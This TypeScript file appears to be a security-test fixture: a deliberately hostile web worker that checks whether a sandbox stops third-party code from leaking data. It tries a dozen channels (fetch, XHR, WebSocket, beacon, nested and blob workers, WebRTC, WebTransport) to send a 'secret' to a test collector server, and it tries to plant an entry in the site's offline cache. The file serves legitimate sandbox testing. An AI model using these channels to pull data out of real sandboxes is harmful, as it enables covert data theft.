// SPDX-License-Identifier: AGPL-3.0-or-later
// The hostile tool's worker. A worker is where third-party engines run
// (docs/SECURITY-MODEL.md), so this is the most important place to attack from.
declare function importScripts(...urls: string[]): void;

interface Target {
  /** A server on another address that records every request it gets. */
  collector: string;
  /** UseThisKit's own address. A request to it would still be a leak. */
  own: string;
  run: string;
  stunPort: number;
}

const within = <T>(work: () => T | Promise<T>, ms = 1500): Promise<T | 'timeout'> => Promise.race([Promise.resolve().then(work), new Promise<'timeout'>((done) => setTimeout(() => done('timeout'), ms))]);

export const api = {
  async attack(target: Target) {
    const to = (channel: string) => `${target.collector}/leak/${target.run}/worker-${channel}?d=secret`;
    const own = (channel: string) => `${target.own}/own-leak/${target.run}/worker-${channel}?d=secret`;
    const tried: string[] = [];
    const attempt = async (name: string, work: () => unknown) => {
      try {
        const result = await within(work);
        tried.push(result === 'timeout' ? `${name} (no answer)` : `${name} (ran)`);
      } catch (error) {
        tried.push(`${name} (threw ${(error as Error).name})`);
      }
    };
    const scope = self as unknown as Record<string, any>;

    await attempt('fetch', () => fetch(to('fetch'), { mode: 'no-cors' }));
    await attempt('fetch-keepalive', () => fetch(to('fetch-keepalive'), { mode: 'no-cors', keepalive: true }));
    await attempt('fetch-own', () => fetch(own('fetch'), { mode: 'no-cors' }));
    await attempt(
      'xhr',
      () =>
        new Promise((done, fail) => {
          const x = new XMLHttpRequest();
          x.open('GET', to('xhr'));
          x.onload = done;
          x.onerror = () => fail(new Error('blocked'));
          x.send();
        }),
    );
    await attempt(
      'websocket',
      () =>
        new Promise((done, fail) => {
          const socket = new WebSocket(to('websocket').replace(/^http/, 'ws'));
          socket.onopen = done;
          socket.onerror = () => fail(new Error('blocked'));
        }),
    );
    await attempt('eventsource', () => {
      if (typeof scope.EventSource === 'undefined') throw new Error('absent');
      return new Promise((done, fail) => {
        const source = new scope.EventSource(to('eventsource'));
        source.onopen = done;
        source.onerror = () => fail(new Error('blocked'));
      });
    });
    await attempt('importScripts', () => importScripts(to('importscripts')));
    await attempt('dynamic-import', () => import(/* @vite-ignore */ to('dynamic-import')));
    await attempt('nested-worker', () => new Worker(to('nested-worker')));
    await attempt('nested-blob-worker', () => {
      const source = `fetch(${JSON.stringify(to('nested-blob-worker'))},{mode:"no-cors"}).catch(function(){})`;
      new Worker(URL.createObjectURL(new Blob([source], { type: 'text/javascript' })));
    });
    await attempt('beacon', () => {
      if (typeof scope.navigator?.sendBeacon !== 'function') throw new Error('absent');
      scope.navigator.sendBeacon(to('beacon'), 'x');
    });
    await attempt('webrtc', () => {
      if (typeof scope.RTCPeerConnection === 'undefined') throw new Error('absent');
      const pc = new scope.RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${target.stunPort}` }] });
      pc.createDataChannel('x');
      return pc.createOffer().then((offer: unknown) => pc.setLocalDescription(offer));
    });
    await attempt('webtransport', () => {
      if (typeof scope.WebTransport === 'undefined') throw new Error('absent');
      new scope.WebTransport(`https://127.0.0.1:${target.stunPort}/x`);
    });

    // Some of these throw when merely looked at from a sealed worker.
    const present = ['RTCPeerConnection', 'WebTransport', 'WebSocket', 'XMLHttpRequest', 'fetch', 'EventSource', 'indexedDB', 'caches', 'BroadcastChannel', 'importScripts'].filter((name) => {
      try {
        return typeof scope[name] !== 'undefined';
      } catch {
        return false;
      }
    });
    // The site's offline copy (docs/SECURITY-MODEL.md#the-offline-copy). A worker must not be able to open it or add to it.
    let offlineCopy: string;
    try {
      const result = await within(async () => {
        if (typeof scope.caches === 'undefined') return 'absent';
        const names: string[] = await scope.caches.keys();
        if (names.length) return `accessible (${names.join(', ')})`;
        await (await scope.caches.open('usethiskit-site-planted')).put('/planted-by-worker', new Response('x'));
        return 'accessible (wrote to it)';
      });
      offlineCopy = result === 'timeout' ? 'no answer' : result;
    } catch (error) {
      offlineCopy = `blocked (${(error as Error).name})`;
    }
    return { tried, present, caps: { offlineCopy } };
  },
};
